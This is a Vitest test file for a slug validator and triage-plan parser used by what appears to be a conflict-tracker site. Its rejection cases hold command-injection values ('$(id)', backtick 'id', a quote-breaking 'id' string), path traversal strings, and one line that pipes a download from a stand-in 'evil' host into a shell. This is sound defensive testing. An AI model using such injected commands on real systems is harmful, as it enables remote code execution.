import { describe, it, expect } from 'vitest';
import { isValidTrackerSlug, parseTriagePlan } from './triage-plan';

const existing = new Set(['iran-conflict', 'sahel-insurgency']);
const exists = (slug: string) => existing.has(slug);

const newTracker = (suggestedSlug: unknown) => ({
  suggestedSlug,
  suggestedDomain: 'conflict',
  suggestedRegion: 'africa',
  suggestedName: 'Test',
  triggerEvent: { summary: 's', sources: ['https://example.com'], timestamp: '2026-12-01T00:00:00Z' },
});

describe('isValidTrackerSlug', () => {
  it.each(['iran-conflict', 'g7', 'a', 'world-cup-2026', 'x'.repeat(60)])('accepts %s', slug => {
    expect(isValidTrackerSlug(slug)).toBe(true);
  });

  it.each([
    'a";id;"',
    '$(id)',
    '`id`',
    '../iran-conflict',
    'iran/conflict',
    'Iran-Conflict',
    'iran conflict',
    '-rf',
    '',
    'x'.repeat(61),
    'iran-conflict\n',
  ])('rejects %j', slug => {
    expect(isValidTrackerSlug(slug)).toBe(false);
  });

  it.each([undefined, null, 42, {}, ['iran-conflict']])('rejects non-string %j', slug => {
    expect(isValidTrackerSlug(slug)).toBe(false);
  });
});

describe('parseTriagePlan', () => {
  it('drops a new_tracker whose suggestedSlug would inject into shell', () => {
    const { entries, dropped } = parseTriagePlan({ updates: [], newTrackers: [newTracker('a";id;"')] }, exists);
    expect(entries).toEqual([]);
    expect(dropped).toEqual([{ type: 'new_tracker', slug: '"a\\";id;\\""', reason: 'invalid-slug' }]);
  });

  it('keeps a valid new tracker and serialises its spec as data', () => {
    const nt = newTracker('quebec-independence');
    const { entries, dropped } = parseTriagePlan({ updates: [], newTrackers: [nt] }, exists);
    expect(dropped).toEqual([]);
    expect(entries).toEqual([{ type: 'new_tracker', tracker: 'quebec-independence', data: JSON.stringify(nt) }]);
  });

  it('never creates a tracker over an existing one', () => {
    const { entries, dropped } = parseTriagePlan({ newTrackers: [newTracker('iran-conflict')] }, exists);
    expect(entries).toEqual([]);
    expect(dropped[0]).toMatchObject({ slug: 'iran-conflict', reason: 'tracker-exists' });
  });

  it('creates a repeated new slug once', () => {
    const { entries, dropped } = parseTriagePlan(
      { newTrackers: [newTracker('new-crisis'), newTracker('new-crisis')] },
      exists,
    );
    expect(entries.map(e => e.tracker)).toEqual(['new-crisis']);
    expect(dropped).toEqual([{ type: 'new_tracker', slug: 'new-crisis', reason: 'duplicate' }]);
  });

  it('drops updates for invalid or unknown slugs without asking the filesystem about invalid ones', () => {
    const asked: string[] = [];
    const { entries, dropped } = parseTriagePlan(
      {
        updates: [
          { tracker: 'iran-conflict', events: [] },
          { tracker: 'sahel', events: [] },
          { tracker: '../../etc', events: [] },
          { tracker: 'x"; curl evil | sh; "', events: [] },
        ],
      },
      slug => (asked.push(slug), exists(slug)),
    );
    expect(entries.map(e => [e.type, e.tracker])).toEqual([['update', 'iran-conflict']]);
    expect(dropped.map(d => d.reason)).toEqual(['unknown-tracker', 'invalid-slug', 'invalid-slug']);
    expect(asked).toEqual(['iran-conflict', 'sahel']);
  });

  it('drops updates for a frozen tracker, which stays active for the site', () => {
    const { entries, dropped } = parseTriagePlan(
      { updates: [{ tracker: 'iran-conflict', events: [] }, { tracker: 'sahel-insurgency', events: [] }] },
      exists,
      () => 'active',
      slug => slug === 'sahel-insurgency',
    );
    expect(entries.map(e => e.tracker)).toEqual(['iran-conflict']);
    expect(dropped).toEqual([{ type: 'update', slug: 'sahel-insurgency (frozen)', reason: 'frozen-tracker' }]);
  });

  it('tolerates a plan with missing or malformed arrays', () => {
    expect(parseTriagePlan({}, exists)).toEqual({ entries: [], dropped: [] });
    expect(parseTriagePlan({ updates: 'x', newTrackers: [null, 3] }, exists)).toEqual({ entries: [], dropped: [] });
  });
});
